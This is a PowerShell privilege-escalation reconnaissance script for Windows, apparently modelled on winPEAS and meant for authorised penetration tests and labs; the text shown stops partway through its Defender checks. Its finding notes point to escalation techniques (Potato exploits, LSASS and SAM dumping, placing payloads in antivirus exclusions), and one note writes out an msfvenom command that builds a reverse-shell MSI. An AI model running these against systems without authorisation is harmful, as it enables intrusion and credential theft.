#Requires -Version 5.0
<#
.SYNOPSIS
    WinRecon - focused Windows situational-awareness / privilege-escalation recon.

.DESCRIPTION
    A modern, low-noise alternative to winPEAS. It runs the checks that actually
    matter, interprets the results, and ends with a prioritised findings list.

    Run it from PowerShell or CMD:
        powershell -NoProfile -ExecutionPolicy Bypass -File .\WinRecon.ps1
        .\WinRecon.ps1 -Full -OutFile C:\Temp\recon.txt

.PARAMETER Full
    Deep scan: wider filesystem hunt, password grep, embedded strings in
    .exe/.dll and database/dump files, SYSVOL/GPP, Wi-Fi keys, event 4104.

.PARAMETER Fast
    Skip slow checks (hotfix list, service SDDL, filesystem hunt).

.PARAMETER OutFile
    Also write the plain-text report to this path.

.PARAMETER NoColor
    Disable ANSI colours (auto-disabled when output is redirected).

.PARAMETER NoFiles
    Skip the filesystem hunt.

.PARAMETER NoSecrets
    Skip credential-hunting checks.

.PARAMETER NoBinaries
    Skip the embedded-strings scan of .exe/.dll files in -Full mode.

.PARAMETER NoDBs
    Skip the strings scan of .db/.sqlite/.bak/.dump files in -Full mode.

.PARAMETER MaxBinaries
    Maximum number of binaries to scan in -Full mode (default 150).

.PARAMETER BinaryTimeout
    Seconds before the binary/database string scan gives up (default 120).

.PARAMETER WriteTest
    Confirm ACL-based writability by actually touching the filesystem/dir.

.PARAMETER Depth
    Recursion depth for the filesystem hunt (default 5).

.NOTES
    ASCII-only output. No network traffic. No files written unless -OutFile is used.
    Built for authorised penetration tests / labs / OSCP-style exams.
#>

[CmdletBinding()]
param(
    [switch]$Full,
    [switch]$Fast,
    [string]$OutFile,
    [switch]$NoColor,
    [switch]$NoFiles,
    [switch]$NoSecrets,
    [switch]$NoBinaries,
    [switch]$NoDBs,
    [int]$MaxBinaries = 150,
    [int]$BinaryTimeout = 120,
    [switch]$WriteTest,
    [int]$Depth = 5
)

$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference    = 'SilentlyContinue'

# ---------------------------------------------------------------------------
# Global state
# ---------------------------------------------------------------------------
$script:Version     = '1.2.0'
$script:StartTime   = Get-Date
$script:Stopwatch   = [System.Diagnostics.Stopwatch]::StartNew()
$script:Log         = [System.Collections.Generic.List[string]]::new()
$script:Findings    = [System.Collections.Generic.List[object]]::new()
$script:FindingKeys = [System.Collections.Generic.HashSet[string]]::new([StringComparer]::OrdinalIgnoreCase)
$script:UseColor    = -not $NoColor
$script:MyName      = ''
$script:MySid       = ''
$script:MyGroups    = @{}
$script:IsAdmin     = $false
$script:DoWriteTest = [bool]$WriteTest
$script:FastMode    = [bool]$Fast
$script:FullMode    = [bool]$Full
$script:WritableCache = @{}

if ($Fast) { $NoFiles = $true }

try { if ([Console]::IsOutputRedirected) { $script:UseColor = $false } } catch { }

$script:FileDangerMask = [int64](0x2 -bor 0x4 -bor 0x10 -bor 0x100 -bor 0x10000 -bor 0x40000 -bor 0x80000 -bor 0x120116 -bor 0x10000000 -bor 0x40000000)
$script:RegDangerMask  = [int64](0x2 -bor 0x4 -bor 0x10000 -bor 0x40000 -bor 0x80000 -bor 0x20006 -bor 0xF003F -bor 0x10000000 -bor 0x40000000)

$script:SkipDirs = @(
    'winsxs','servicing','installer','assembly','microsoft.net','windows defender',
    'catroot','catroot2','driverstore','$recycle.bin','system volume information',
    'node_modules','.git','packages','.nuget','.cache','code cache','gpucache',
    'windows','program files','program files (x86)','programdata','users','perflogs','recovery'
)

# ---------------------------------------------------------------------------
# Output helpers
# ---------------------------------------------------------------------------
function Write-Line {
    [CmdletBinding()]
    param([string]$Text = '', [string]$Color = 'Gray')
    if ($null -eq $Text) { $Text = '' }
    [void]$script:Log.Add($Text)
    if ($script:UseColor) { Write-Host $Text -ForegroundColor $Color } else { Write-Host $Text }
}

function Write-KV {
    param([string]$Key, [string]$Value, [string]$Color = 'White')
    if ($Color -eq 'White') {
        if ($Value -match '(?i)^(yes|enabled|running|true|on)\b') { $Color = 'Green' }
        elseif ($Value -match '(?i)^(no|disabled|stopped|false|off)\b') { $Color = 'DarkGray' }
    }
    $k = ('  ' + $Key).PadRight(30)
    $line = $k + ': ' + $Value
    [void]$script:Log.Add($line)
    if ($script:UseColor) {
        Write-Host ($k + ': ') -NoNewline -ForegroundColor DarkGray
        Write-Host $Value -ForegroundColor $Color
    } else {
        Write-Host $line
    }
}

function Write-Banner {
    param([string]$Text, [string]$Foreground = 'Black', [string]$Background = 'Cyan')
    $line = '  ' + $Text
    [void]$script:Log.Add($line)
    if ($script:UseColor) {
        Write-Host $line -ForegroundColor $Foreground -BackgroundColor $Background
    } else {
        Write-Host $line
    }
}

function Write-Legend {
    if (-not $script:UseColor) { return }
    Write-Host '  Legend: ' -NoNewline -ForegroundColor DarkGray
    Write-Host ' CRIT ' -NoNewline -ForegroundColor White -BackgroundColor DarkRed
    Write-Host ' ' -NoNewline
    Write-Host ' HIGH ' -NoNewline -ForegroundColor Black -BackgroundColor Red
    Write-Host ' ' -NoNewline
    Write-Host ' MED ' -NoNewline -ForegroundColor Black -BackgroundColor Yellow
    Write-Host ' ' -NoNewline
    Write-Host ' LOW ' -NoNewline -ForegroundColor Black -BackgroundColor DarkYellow
    Write-Host ' ' -NoNewline
    Write-Host ' INFO ' -ForegroundColor Gray
}

function Write-Section {
    param([string]$Title)
    Write-Line ''
    Write-Line ('=' * 78) 'DarkCyan'
    Write-Banner ($Title.ToUpper()) 'Black' 'Cyan'
    Write-Line ('=' * 78) 'DarkCyan'
}

function Write-Sub {
    param([string]$Title)
    Write-Line ''
    Write-Line ('  >> ' + $Title) 'Cyan'
}

function Write-Item {
    param([string]$Text, [string]$Color = 'Gray')
    Write-Line ('     ' + $Text) $Color
}

function Format-Size {
    param([long]$Bytes)
    if ($Bytes -ge 1GB) { return ('{0:N1} GB' -f ($Bytes / 1GB)) }
    if ($Bytes -ge 1MB) { return ('{0:N1} MB' -f ($Bytes / 1MB)) }
    if ($Bytes -ge 1KB) { return ('{0:N0} KB' -f ($Bytes / 1KB)) }
    return "$Bytes B"
}

function Test-PasswordLikeToken {
    param([string]$s, [switch]$Strict)
    if ([string]::IsNullOrWhiteSpace($s)) { return $false }
    $t = $s.Trim('"', "'", ',', ';', '.', ')', '(', '[', ']', '{', '}')
    if ($t.Length -lt 6 -or $t.Length -gt 72) { return $false }
    if ($t -match '[\\/:*?"<>|]') { return $false }
    if ($t -match '(?i)\.(exe|dll|sys|ps1|bat|cmd|txt|log|xml|json|config|ini|msi|zip|7z|rar|png|jpg|jpeg|gif|pdf|docx?|xlsx?)$') { return $false }
    if ($t -match '^(?i)(true|false|null|none|default|password|passwd|pwd|secret|token|admin|administrator|system|user|domain|localhost|microsoft|windows|program|files|users|support|guest|krbtgt|office|powershell|cmd|http|https)$') { return $false }
    if ($t -match '^(?i)(windows|win|server|office|visual|dotnet|msvc|vcruntime|api-ms|ucrt|netfx|directx|adobe|chrome|firefox|edge|powershell|python|node|php|java|ruby|perl)\d') { return $false }
    if ($t -match '^[0-9a-fA-F]{32,}$') { return $false }
    if ($t -match '^S-\d-\d+-(\d+-){1,14}\d+$') { return $false }
    if ($t -match '^[0-9a-fA-F]{8}-([0-9a-fA-F]{4}-){3}[0-9a-fA-F]{12}$') { return $false }
    if ($t -match '^(?i)(cve|ms|kb)[-_]?\d') { return $false }
    if ($t -match '^[A-Za-z][A-Za-z0-9_-]*\d+(\.\d+)+') { return $false }
    if ($t -match '^v?\d+(\.\d+)+') { return $false }
    if ($t -match '^\d+$') { return $false }
    $lower  = $t -cmatch '[a-z]'
    $upper  = $t -cmatch '[A-Z]'
    $digit  = $t -match '[0-9]'
    $letter = $t -match '[A-Za-z]'
    $sym    = $t -match '[^A-Za-z0-9]'
    if ($lower -and $upper -and $digit -and $t.Length -ge 8) { return $true }
    if (-not $Strict -and $letter -and $digit -and $t.Length -ge 6 -and -not $sym) { return $true }
    if (-not $Strict -and $sym -and $digit -and $letter -and $t.Length -ge 8) { return $true }
    return $false
}

function Get-FileStrings {
    param([string]$Path, [int]$MinLen = 6)
    $out = [System.Collections.Generic.List[string]]::new()
    try { $bytes = [System.IO.File]::ReadAllBytes($Path) } catch { return $out }
    if (-not $bytes -or $bytes.Length -eq 0) { return $out }
    $pattern = '[ -~]{' + [Math]::Max(4, $MinLen) + ',}'
    try {
        $ascii = [System.Text.Encoding]::ASCII.GetString($bytes)
        foreach ($m in [regex]::Matches($ascii, $pattern)) { [void]$out.Add($m.Value) }
    } catch { }
    try {
        $even = $bytes.Length - ($bytes.Length % 2)
        if ($even -gt 0) {
            $uni = [System.Text.Encoding]::Unicode.GetString($bytes, 0, $even)
            foreach ($m in [regex]::Matches($uni, $pattern)) { [void]$out.Add($m.Value) }
        }
    } catch { }
    return $out
}

function Add-Finding {
    param(
        [ValidateSet('CRITICAL', 'HIGH', 'MEDIUM', 'LOW', 'INFO')]
        [string]$Severity,
        [string]$Title,
        [string]$Detail = ''
    )
    $key = "$Severity|$Title|$Detail"
    if (-not $script:FindingKeys.Add($key)) { return }

    $script:Findings.Add([pscustomobject]@{
        Severity = $Severity
        Title    = $Title
        Detail   = $Detail
    })

    $color = 'Gray'
    $tag = '[INFO]'
    $tagFg = 'Gray'
    $tagBg = $null
    switch ($Severity) {
        'CRITICAL' { $color = 'White';      $tag = '[CRIT]'; $tagFg = 'White'; $tagBg = 'DarkRed' }
        'HIGH'     { $color = 'Red';        $tag = '[HIGH]'; $tagFg = 'Black'; $tagBg = 'Red' }
        'MEDIUM'   { $color = 'Yellow';     $tag = '[MED ]'; $tagFg = 'Black'; $tagBg = 'Yellow' }
        'LOW'      { $color = 'DarkYellow'; $tag = '[LOW ]'; $tagFg = 'Black'; $tagBg = 'DarkYellow' }
        default    { $color = 'Gray';       $tag = '[INFO]'; $tagFg = 'Gray';  $tagBg = $null }
    }

    $plain = "  $tag $Title"
    [void]$script:Log.Add($plain)
    if ($script:UseColor) {
        if ($tagBg) {
            Write-Host ("  $tag ") -NoNewline -ForegroundColor $tagFg -BackgroundColor $tagBg
            Write-Host (" " + $Title) -ForegroundColor $color
        } else {
            Write-Host $plain -ForegroundColor $color
        }
    } else {
        Write-Host $plain
    }
    if ($Detail) { Write-Line ("         $Detail") 'DarkGray' }
}

# ---------------------------------------------------------------------------
# Identity / ACL helpers
# ---------------------------------------------------------------------------
function Initialize-Identity {
    try {
        $id = [System.Security.Principal.WindowsIdentity]::GetCurrent()
        $script:MyName = $id.Name
        if ($id.User) { $script:MySid = $id.User.Value }
        $script:MyGroups = @{}
        if ($id.Groups) {
            foreach ($g in $id.Groups) {
                if ($g) { $script:MyGroups[$g.Value] = $true }
            }
        }
        $principal = [System.Security.Principal.WindowsPrincipal]::new($id)
        $script:IsAdmin = $principal.IsInRole([System.Security.Principal.WindowsBuiltInRole]::Administrator)
    } catch {
        $script:MyName = "$env:USERDOMAIN\$env:USERNAME"
    }
}

function Test-SidApplies {
    param([string]$Sid)
    if (-not $Sid) { return $false }
    if ($Sid -eq $script:MySid) { return $true }
    if ($script:MyGroups.ContainsKey($Sid)) {
        if ($Sid -eq 'S-1-5-32-544' -and -not $script:IsAdmin) { return $false }
        return $true
    }
    switch ($Sid) {
        'S-1-1-0'     { return $true }
        'S-1-5-32-545' { return $true }
        'S-1-5-11'    { return $true }
        'S-1-5-4'     { return $true }
        'S-1-5-32-544' { return $script:IsAdmin }
    }
    return $false
}

function Test-AclWritable {
    param($Acl)
    if ($null -eq $Acl) { return $false }
    $allow = $false
    $deny = $false
    foreach ($ace in @($Acl.Access)) {
        try {
            if ($ace -isnot [System.Security.AccessControl.FileSystemAccessRule]) { continue }
            $sid = $ace.IdentityReference.Translate([System.Security.Principal.SecurityIdentifier]).Value
            if (-not (Test-SidApplies $sid)) { continue }
            $mask = [int64]$ace.FileSystemRights
            if (($mask -band $script:FileDangerMask) -eq 0) { continue }
            if ($ace.AccessControlType -eq 'Deny') { $deny = $true } else { $allow = $true }
        } catch { }
    }
    if ($deny) { return $false }
    if ($allow) { return $true }
    try {
        if ($Acl.Owner) {
            $ownerSid = ([System.Security.Principal.NTAccount]$Acl.Owner).Translate([System.Security.Principal.SecurityIdentifier]).Value
            if ($ownerSid -eq $script:MySid) { return $true }
        }
    } catch { }
    return $false
}

function Test-RegAclWritable {
    param($Acl)
    if ($null -eq $Acl) { return $false }
    $allow = $false
    $deny = $false
    foreach ($ace in @($Acl.Access)) {
        try {
            if ($ace -isnot [System.Security.AccessControl.RegistryAccessRule]) { continue }
            $sid = $ace.IdentityReference.Translate([System.Security.Principal.SecurityIdentifier]).Value
            if (-not (Test-SidApplies $sid)) { continue }
            $mask = [int64]$ace.RegistryRights
            if (($mask -band $script:RegDangerMask) -eq 0) { continue }
            if ($ace.AccessControlType -eq 'Deny') { $deny = $true } else { $allow = $true }
        } catch { }
    }
    if ($deny) { return $false }
    if ($allow) { return $true }
    try {
        if ($Acl.Owner) {
            $ownerSid = ([System.Security.Principal.NTAccount]$Acl.Owner).Translate([System.Security.Principal.SecurityIdentifier]).Value
            if ($ownerSid -eq $script:MySid) { return $true }
        }
    } catch { }
    return $false
}

function Test-FileWritable {
    param([string]$Path)
    if ([string]::IsNullOrWhiteSpace($Path)) { return $false }
    try {
        if (-not (Test-Path -LiteralPath $Path -ErrorAction Stop)) { return $false }
        $acl = Get-Acl -LiteralPath $Path -ErrorAction Stop
        if (-not (Test-AclWritable $acl)) { return $false }
        if ($script:DoWriteTest) {
            $item = Get-Item -LiteralPath $Path -Force -ErrorAction Stop
            if ($item.PSIsContainer) {
                $probe = Join-Path $Path ('.wr_' + [guid]::NewGuid().ToString('N') + '.tmp')
                $fs = [System.IO.File]::Open($probe, [System.IO.FileMode]::CreateNew, [System.IO.FileAccess]::Write, [System.IO.FileShare]::None)
                $fs.Close()
                Remove-Item -LiteralPath $probe -Force -ErrorAction SilentlyContinue
            } else {
                $fs = [System.IO.File]::Open($Path, [System.IO.FileMode]::Open, [System.IO.FileAccess]::Write, [System.IO.FileShare]::ReadWrite)
                $fs.Close()
            }
        }
        return $true
    } catch { return $false }
}

function Test-FileWritableCached {
    param([string]$Path)
    if ([string]::IsNullOrWhiteSpace($Path)) { return $false }
    $key = $Path.ToLowerInvariant()
    if ($script:WritableCache.ContainsKey($key)) { return $script:WritableCache[$key] }
    $result = Test-FileWritable $Path
    $script:WritableCache[$key] = $result
    return $result
}

function Test-RegWritable {
    param([string]$Path)
    try {
        $acl = Get-Acl -LiteralPath $Path -ErrorAction Stop
        return (Test-RegAclWritable $acl)
    } catch { return $false }
}

# ---------------------------------------------------------------------------
# Path helpers
# ---------------------------------------------------------------------------
function Get-ExePath {
    param([string]$CommandLine)
    if ([string]::IsNullOrWhiteSpace($CommandLine)) { return $null }
    $c = $CommandLine.Trim()
    if ($c.StartsWith('"')) {
        $end = $c.IndexOf('"', 1)
        if ($end -gt 1) { return $c.Substring(1, $end - 1) }
    }
    if ($c -match '^(.*?\.exe)(\s|$)') { return $matches[1] }
    if ($c -match '^(.+?\.(exe|com|bat|cmd|ps1|vbs))(\s|$)') { return $matches[1] }
    return ($c -split '\s+')[0]
}

function Resolve-PathLoose {
    param([string]$Path)
    if ([string]::IsNullOrWhiteSpace($Path)) { return $null }
    $p = $Path.Trim()
    $p = $p -replace '^\\\\\?\\', ''
    $p = $p -replace '^\\\?\?\\', ''
    $p = [Environment]::ExpandEnvironmentVariables($p)
    $sysRoot = $env:SystemRoot
    if (-not $sysRoot) { $sysRoot = 'C:\Windows' }
    if ($p -match '^\\SystemRoot\\') { $p = $p -replace '^\\SystemRoot', $sysRoot }
    elseif ($p -match '^SystemRoot\\') { $p = $p -replace '^SystemRoot', $sysRoot }
    elseif ($p -match '^(?i)system32\\') { $p = $sysRoot.TrimEnd('\') + '\' + $p }
    return $p
}

function Get-UnquotedCandidates {
    param([string]$PathName)
    $out = @()
    if ([string]::IsNullOrWhiteSpace($PathName)) { return $out }
    $p = $PathName.Trim()
    if ($p.StartsWith('"')) { return $out }
    $idx = $p.ToLowerInvariant().IndexOf('.exe')
    if ($idx -lt 0) { return $out }
    $exe = $p.Substring(0, $idx + 4)
    for ($i = 0; $i -lt $exe.Length; $i++) {
        if ($exe[$i] -eq ' ') {
            $cand = $exe.Substring(0, $i) + '.exe'
            $slash = $cand.LastIndexOf('\')
            $parent = $null
            if ($slash -eq 2) { $parent = $cand.Substring(0, 3) }
            elseif ($slash -gt 2) { $parent = $cand.Substring(0, $slash) }
            if ($parent) {
                $out += [pscustomobject]@{ Candidate = $cand; Dir = $parent }
            }
        }
    }
    return $out
}

# ---------------------------------------------------------------------------
# Section: Context
# ---------------------------------------------------------------------------
function Invoke-Context {
    Write-Section 'Context'

    Initialize-Identity

    $os   = Get-CimInstance Win32_OperatingSystem -ErrorAction SilentlyContinue
    $cs   = Get-CimInstance Win32_ComputerSystem -ErrorAction SilentlyContinue
    $bios = Get-CimInstance Win32_BIOS -ErrorAction SilentlyContinue

    $hostName = if ($env:COMPUTERNAME) { $env:COMPUTERNAME } else { $os.CSName }
    $domain   = if ($cs -and $cs.Domain) { $cs.Domain } else { $env:USERDOMAIN }
    $partOfDomain = $false
    if ($cs) { $partOfDomain = [bool]$cs.PartOfDomain }

    $osName = ''
    if ($os) { $osName = "$($os.Caption) $($os.Version) (build $($os.BuildNumber)) $($os.OSArchitecture)".Trim() }

    $integrity = ''
    $wg = @()
    try { $wg = @(& whoami /groups 2>$null) } catch { }
    foreach ($l in $wg) {
        if ($l -match 'Mandatory Label\\(.+?)\s*$') { $integrity = $matches[1]; break }
    }

    $uptime = ''
    if ($os -and $os.LastBootUpTime) {
        $ts = (Get-Date) - $os.LastBootUpTime
        $uptime = '{0}d {1}h {2}m' -f $ts.Days, $ts.Hours, $ts.Minutes
    }

    Write-Line ("  WinRecon v{0}   {1}   {2}" -f $script:Version, $hostName, (Get-Date -Format 'yyyy-MM-dd HH:mm:ss')) 'Cyan'
    Write-KV 'User'        $script:MyName
    Write-KV 'Host'        ("{0}  ({1})" -f $hostName, $(if ($partOfDomain) { "domain: $domain" } else { 'workgroup' }))
    Write-KV 'OS'          $osName
    if ($os -and $os.InstallDate) { Write-KV 'Installed' ($os.InstallDate.ToString('yyyy-MM-dd')) }
    if ($uptime) { Write-KV 'Uptime' $uptime }
    if ($bios -and $bios.SerialNumber) { Write-KV 'BIOS serial' $bios.SerialNumber.Trim() }

    $model = ''
    if ($cs) { $model = ("$($cs.Manufacturer) $($cs.Model)").Trim() }
    $vmHints = @('VirtualBox', 'VMware', 'Virtual Machine', 'KVM', 'QEMU', 'Hyper-V', 'Xen', 'Bochs', 'Parallels')
    $isVm = $false
    foreach ($h in $vmHints) { if ($model -match [regex]::Escape($h)) { $isVm = $true; break } }
    if ($model) { Write-KV 'Model' ($model + $(if ($isVm) { '  (virtual machine)' } else { '' })) }

    if ($script:IsAdmin) {
        Write-KV 'Elevated' 'YES  (high integrity - privileged checks available)' 'Green'
    } else {
        Write-KV 'Elevated' 'NO  (medium integrity - service/task/ACL detail may be limited)' 'Yellow'
    }
    if ($integrity) { Write-KV 'Integrity' $integrity }
    Write-KV 'PowerShell' ("{0}  ({1} bit, {2})" -f $PSVersionTable.PSVersion, $(if ([Environment]::Is64BitProcess) { 64 } else { 32 }), $ExecutionContext.SessionState.LanguageMode)

    if ($ExecutionContext.SessionState.LanguageMode -ne 'FullLanguage') {
        Add-Finding 'MEDIUM' 'PowerShell is in constrained language mode' 'Many checks may fail; try a different host or bypass.'
    }

    # UAC
    $uac = Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System' -ErrorAction SilentlyContinue
    if ($uac) {
        $lua = $uac.EnableLUA
        $cba = $uac.ConsentPromptBehaviorAdmin
        Write-KV 'UAC' ("EnableLUA={0}  ConsentPromptBehaviorAdmin={1}" -f $lua, $cba)
    }

    if (-not $script:IsAdmin -and $script:MyGroups.ContainsKey('S-1-5-32-544')) {
        Write-Line '  NOTE: you are a local administrator but not elevated. Re-run from an elevated shell for full coverage.' 'Yellow'
    }
}

# ---------------------------------------------------------------------------
# Section: Token privileges
# ---------------------------------------------------------------------------
function Invoke-Privileges {
    Write-Section 'Token privileges'

    $raw = @()
    try { $raw = @(& whoami /priv 2>$null) } catch { }
    if (-not $raw -or $raw.Count -eq 0) {
        Write-Line '  whoami /priv failed.' 'DarkGray'
        return
    }

    $privs = @()
    foreach ($line in $raw) {
        if ($line -match '^\s*(Se[A-Za-z]+Privilege)\s{2,}(.*?)\s{2,}(Enabled|Disabled)(?:\s|$)') {
            $privs += [pscustomobject]@{
                Name  = $matches[1]
                Desc  = $matches[2].Trim()
                State = $matches[3]
            }
        }
    }

    if ($privs.Count -eq 0) { Write-Line '  Could not parse privilege table.' 'DarkGray'; return }

    $notes = @{
        'SeImpersonatePrivilege'          = @('HIGH', 'Potato family: GodPotato / PrintSpoofer / RoguePotato -> SYSTEM')
        'SeAssignPrimaryTokenPrivilege'   = @('HIGH', 'Token impersonation (RoguePotato / JuicyPotato)')
        'SeBackupPrivilege'               = @('HIGH', 'Read any file: dump SAM/SYSTEM (secretsdump) or copy protected files')
        'SeRestorePrivilege'              = @('HIGH', 'Write any file: replace a protected SYSTEM binary')
        'SeTakeOwnershipPrivilege'        = @('HIGH', 'Take ownership of files/registry keys -> read/write protected data')
        'SeDebugPrivilege'                = @('HIGH', 'Debug/inject into SYSTEM processes -> dump LSASS / migrate')
        'SeLoadDriverPrivilege'           = @('HIGH', 'Load a malicious kernel driver')
        'SeManageVolumePrivilege'         = @('HIGH', 'Raw volume writes (SeManageVolumeExploit) -> write anywhere')
        'SeCreateTokenPrivilege'          = @('CRITICAL', 'Create arbitrary tokens -> direct SYSTEM')
        'SeTcbPrivilege'                  = @('CRITICAL', 'Act as part of the OS -> token creation / auth bypass')
        'SeTrustedCredManAccessPrivilege' = @('HIGH', 'Read Windows Credential Manager secrets')
        'SeRelabelPrivilege'              = @('MEDIUM', 'Modify integrity labels')
        'SeCreateSymbolicLinkPrivilege'   = @('MEDIUM', 'Create symlinks; useful for file-write / hardlink attacks')
        'SeSecurityPrivilege'             = @('MEDIUM', 'Manage auditing/security log; can clear event logs')
        'SeEnableDelegationPrivilege'     = @('MEDIUM', 'Configure Kerberos delegation')
        'SeCreateGlobalPrivilege'         = @('LOW', 'Create global objects (named pipes/sections)')
        'SeSystemtimePrivilege'           = @('LOW', 'Change system time (can affect Kerberos)')
        'SeSyncAgentPrivilege'            = @('LOW', 'Directory synchronization')
        'SeShutdownPrivilege'             = @('LOW', 'Reboot: useful with auto-start services you can modify')
        'SeRemoteShutdownPrivilege'       = @('LOW', 'Shut down remote machine')
        'SeMachineAccountPrivilege'       = @('LOW', 'Join a machine account to the domain')
    }

    $enabled = @($privs | Where-Object { $_.State -eq 'Enabled' })
    Write-Line ("  Enabled ({0}):" -f $enabled.Count) 'DarkGray'
    foreach ($p in $privs) {
        $isEnabled = ($p.State -eq 'Enabled')
        $n = $notes[$p.Name]
        if ($isEnabled) {
            $color = 'White'
            if ($n) { $color = if ($n[0] -eq 'CRITICAL' -or $n[0] -eq 'HIGH') { 'Red' } else { 'Yellow' } }
            Write-Line ("   * {0,-34} {1}" -f $p.Name, $p.Desc) $color
            if ($n) {
                Write-Line ("       -> {0}" -f $n[1]) 'DarkGray'
                if ($n[0] -eq 'CRITICAL' -or $n[0] -eq 'HIGH') {
                    Add-Finding $n[0] "Privilege enabled: $($p.Name)" $n[1]
                }
            }
        }
    }

    $disabledDanger = @($privs | Where-Object { $_.State -ne 'Enabled' -and $notes.ContainsKey($_.Name) })
    if ($disabledDanger.Count -gt 0) {
        Write-Line ''
        Write-Line '  Not enabled (would be useful if you elevate):' 'DarkGray'
        foreach ($p in $disabledDanger) {
            $n = $notes[$p.Name]
            Write-Line ("   - {0,-34} {1}" -f $p.Name, $n[0]) 'DarkGray'
        }
    }
}

# ---------------------------------------------------------------------------
# Section: Users / groups / sessions
# ---------------------------------------------------------------------------
function Invoke-UsersAndGroups {
    Write-Section 'Users, groups and sessions'

    Write-Sub 'Local users'
    $users = $null
    try { $users = @(Get-LocalUser -ErrorAction Stop) } catch { }
    if ($users -and $users.Count -gt 0) {
        foreach ($u in $users) {
            $flags = @()
            if ($u.Enabled) { $flags += 'enabled' } else { $flags += 'disabled' }
            $last = ''
            if ($u.LastLogon) { $last = 'last-logon ' + $u.LastLogon.ToString('yyyy-MM-dd') } else { $last = 'never logged on' }
            $desc = ''
            if ($u.Description) { $desc = '  "' + ($u.Description -replace '\s+', ' ').Trim() + '"' }
            Write-Line ("   {0,-22} {1,-10} {2}{3}" -f $u.Name, ($flags -join ','), $last, $desc)

            if ($u.Description -and $u.Description -match '(?i)(pass|pwd|cred|secret)') {
                Add-Finding 'MEDIUM' "User description hints at credentials: $($u.Name)" $u.Description
            }
            if ($u.PSObject.Properties['PasswordRequired'] -and $u.PasswordRequired -eq $false) {
                Add-Finding 'MEDIUM' "Account does not require a password: $($u.Name)" 'Can be used for lateral movement / runas.'
            }
            if ($u.PSObject.Properties['PasswordExpires'] -and $u.PasswordExpires -and $u.PasswordExpires.Year -lt 1990) {
                Add-Finding 'LOW' "Password never expires: $($u.Name)" ''
            }
        }
    } else {
        $nu = @()
        try { $nu = @(& net user 2>$null) } catch { }
        foreach ($l in $nu) { Write-Line ("   " + $l.Trim()) }
    }

    Write-Sub 'Interesting group members'
    $wanted = @('Administrators', 'Remote Desktop Users', 'Backup Operators', 'Hyper-V Administrators',
                'Remote Management Users', 'Distributed COM Users', 'Performance Monitor Users', 'Replicator')
    $baseline = @('Administrator', 'Domain Admins', 'Enterprise Admins', 'SYSTEM', 'LOCAL SERVICE', 'NETWORK SERVICE', 'Domain Controllers')
    foreach ($g in $wanted) {
        $members = $null
        try { $members = @(Get-LocalGroupMember -Group $g -ErrorAction Stop) } catch { continue }
        if (-not $members -or $members.Count -eq 0) { continue }
        Write-Line ("   {0}:" -f $g) 'Cyan'
        foreach ($m in $members) {
            $nm = $m.Name
            $tags = @()
            if ($m.ObjectClass) { $tags += $m.ObjectClass }
            if ($m.PrincipalSource) { $tags += $m.PrincipalSource }
            $extra = ''
            if ($tags.Count -gt 0) { $extra = '  [' + ($tags -join ', ') + ']' }
            Write-Line ("      - {0}{1}" -f $nm, $extra)
            $leaf = ($nm -split '\\')[-1]
            if ($g -eq 'Administrators' -and $m.ObjectClass -eq 'Group') {
                Add-Finding 'INFO' "Nested group in Administrators: $nm" 'Check its members - custom admin groups are often overlooked.'
            } elseif ($g -eq 'Administrators' -and ($baseline -notcontains $leaf)) {
                Add-Finding 'INFO' "Non-default local admin: $nm" "Member of Administrators (group $g)."
            }
        }
    }

    Write-Sub 'Logged-on sessions'
    $q = @()
    try { $q = @(& quser 2>$null) } catch { }
    if (-not $q -or $q.Count -eq 0) { try { $q = @(& qwinsta 2>$null) } catch { } }
    if ($q -and $q.Count -gt 0) {
        foreach ($l in $q) { Write-Line ("   " + $l.TrimEnd()) }
    } else {
        Write-Line '   no interactive sessions found' 'DarkGray'
    }

    Write-Sub 'Password policy'
    $na = @()
    try { $na = @(& net accounts 2>$null) } catch { }
    foreach ($l in $na) {
        if ($l -match '\S') { Write-Line ("   " + $l.Trim()) }
    }
}

# ---------------------------------------------------------------------------
# Section: System / defences
# ---------------------------------------------------------------------------
function Invoke-SystemDefences {
    Write-Section 'System hardening and defences'

    # AlwaysInstallElevated
    $aieHklm = $false
    $aieHkcu = $false
    $v = $null
    $v = (Get-ItemProperty 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\Installer' -ErrorAction SilentlyContinue).AlwaysInstallElevated
    if ($v -eq 1) { $aieHklm = $true }
    $v = (Get-ItemProperty 'HKCU:\SOFTWARE\Policies\Microsoft\Windows\Installer' -ErrorAction SilentlyContinue).AlwaysInstallElevated
    if ($v -eq 1) { $aieHkcu = $true }
    Write-KV 'AlwaysInstallElevated' ("HKLM={0}  HKCU={1}" -f $aieHklm, $aieHkcu)
    if ($aieHklm -and $aieHkcu) {
        Add-Finding 'CRITICAL' 'AlwaysInstallElevated is enabled' 'Any .msi runs as SYSTEM: msfvenom -p windows/x64/shell_reverse_tcp LHOST=x LPORT=y -f msi -o evil.msi'
    } elseif ($aieHklm -or $aieHkcu) {
        Add-Finding 'LOW' 'AlwaysInstallElevated is partially set' "Needs both HKLM and HKCU = 1 (HKLM=$aieHklm HKCU=$aieHkcu)."
    }

    # Windows Defender
    $mp = $null
    try { $mp = Get-MpComputerStatus -ErrorAction Stop } catch { }
    if ($mp) {
        Write-KV 'Defender' ("RealTime={0}  Antivirus={1}  Engine={2}" -f $mp.RealTimeProtectionEnabled, $mp.AntivirusEnabled, $mp.AMEngineVersion)
        if ($mp.RealTimeProtectionEnabled -eq $false) {
            Add-Finding 'MEDIUM' 'Defender real-time protection is disabled' 'Payloads can be dropped and executed more freely.'
        }
        $pref = $null
        try { $pref = Get-MpPreference -ErrorAction Stop } catch { }
        if ($pref) {
            $exPaths = @($pref.ExclusionPath | Where-Object { $_ })
            $exProcs = @($pref.ExclusionProcess | Where-Object { $_ })
            if ($exPaths.Count -gt 0 -or $exProcs.Count -gt 0) {
                if ($exPaths.Count -gt 0) { Write-KV 'AV exclusions (path)' (($exPaths | Select-Object -First 10) -join '; ') }
                if ($exProcs.Count -gt 0) { Write-KV 'AV exclusions (proc)' (($exProcs | Select-Object -First 10) -join '; ') }
                Add-Finding 'MEDIUM' 'Defender exclusions configured' 'Dropping payloads into excluded paths/processes avoids scanning.'
            }
            if ($pref.DisableRealtimeMonitoring -eq $true) {
                Add-Finding 'MEDIUM' 'Defender real-time monitoring disabled by policy' ''
            }
        }
    } else {
        $wd = Get-Service -Name WinDefend -ErrorAction SilentlyContinue
